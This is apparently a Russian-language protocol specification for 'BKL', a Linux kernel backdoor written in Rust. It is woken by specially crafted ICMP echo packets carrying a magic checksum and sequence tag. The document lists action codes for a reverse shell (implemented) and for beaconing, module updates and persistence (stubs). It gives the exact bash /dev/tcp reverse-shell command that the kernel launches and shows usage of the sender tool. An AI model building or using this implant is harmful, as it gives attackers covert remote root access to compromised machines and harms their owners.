# Протокол ICMP-триггера (BKL)

## Триггер

IPv4 **ICMP Echo Request**, `type = 8`, `code = 0`.

| Поле | Значение |
|---|---|
| `type` | `8` (ICMP_ECHO) |
| `code` | `0` |
| `sequence` | `0x14XX` — `0x14` метка, `XX` код действия (`ActionKind`) |
| `identifier` | подбирается отправителем так, чтобы ICMP checksum был равен `0x1929` |
| `payload` | `Data` действия |

Условия срабатывания в ядре (`src/trigger/icmp.rs`):
`type == 8 && code == 0 && checksum == 0x1929 && (seq & 0xff00) == 0x1400`.

## Action

Код действия — младший байт `sequence`: `seq = 0x1400 | action_code`.

| code | Action | Статус | Payload (Data) |
|---|---|---|---|
| `0x01` | `RevShell` | реализовано | `[4 байта IPv4 C2 (network order)] + [u16 port BE, опц.; по умолч. 8081]` |
| `0x02` | `BeaconStart` | заглушка | — |
| `0x03` | `UpdateLkm` | заглушка | — |
| `0x04` | `Persistence` | заглушка | — |
| `0x05` | `Test` | лог data_len | произвольные данные |

`RevShell`: ядро (в контексте softirq) делает `call_usermodehelper_setup` с `GFP_ATOMIC`
и `call_usermodehelper_exec(..., UMH_NO_WAIT)`; запускает
`/bin/bash -c "bash -i >& /dev/tcp/<ip>/<port> 0>&1"`.

## Отправка

Пользовательская утилита: `~/BKL/tools` (`cargo build` → `~/BKL/target/debug/tools`).

```
sudo ./target/debug/tools <dst_ip> <action> [arg]
  revshell <c2_ip[:port]>
  test <hex-data>
  beacon | update | persist
```

`identifier` вычисляется так: сумма 16-битных слов ICMP-сообщения (с `identifier=0`,
`checksum=0`) + `patch_word` → identifier, при котором итоговый ICMP checksum равен
`TARGET_ICMP_CHECKSUM = 0x1929`.
